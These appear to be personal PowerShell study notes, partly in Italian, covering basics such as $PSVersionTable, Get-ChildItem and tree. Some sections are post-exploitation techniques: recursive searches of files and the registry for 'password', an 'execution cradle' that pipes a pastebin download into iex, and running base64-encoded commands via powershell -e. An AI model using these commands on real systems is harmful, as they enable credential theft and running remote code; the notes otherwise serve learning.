```table-of-contents
```

# powershell version

```powershell
PS C:\users\sugo> $PSVersionTable

Name                           Value
----                           -----
PSVersion                      5.1.26100.7705
PSEdition                      Desktop
PSCompatibleVersions           {1.0, 2.0, 3.0, 4.0...}
BuildVersion                   10.0.26100.7705
CLRVersion                     4.0.30319.42000
WSManStackVersion              3.0
PSRemotingProtocolVersion      2.3
SerializationVersion           1.1.0.1


PS C:\users\sugo>
```
# get-childitem

returns **objects**, not plain text elements

```powershell
PS C:\users> Get-ChildItem


    Directory: C:\users


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----        09/09/2025     23:02                hdg
d-----        09/09/2025     23:00                marzia
d-r---        09/09/2025     23:52                Public
d-----        26/01/2026     23:32                sugo
```

l'output è inserito in una sorta di array?

```powershell
PS C:\users> $items = Get-ChildItem
PS C:\users> echo $items[2].Fullname
C:\users\Public
PS C:\users>
```

# tree

```powershell
tree /F
```

# cercare stringa ricorsivamente

```powershell
PS C:\users\sugo> findstr /SIM /C:"password" *.txt
```

`/S` ricorsivamente
`/I` case insensitive
`/M` ritorna l'elenco degli *oggetti* che matchano

# reg query

cerca chiavi il cui nome contiene "password" (in local_machine)

```powershell
reg query HKLM /f password /t REG_SZ /s
```

# execution cradle

```powershell
iex (Invoke-WebRequest -Uri 'http://pastebin.com/raw/xxxxxx'
```

# base64

```powershell
PS C:\users\sugo> [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Host "rofl!"'))
VwByAGkAdABlAC0ASABvAHMAdAAgACIAcgBvAGYAbAAhACIA
PS C:\users\sugo> powershell.exe -e "VwByAGkAdABlAC0ASABvAHMAdAAgACIAcgBvAGYAbAAhACIA"
rofl!
```

# informazioni generali sul sistema

## uptime

```powershell
Get-WmiObject Win32_OperatingSystem |ForEach-Object { $_.ConvertToDateTime($_.LastBootUpTime) }
```

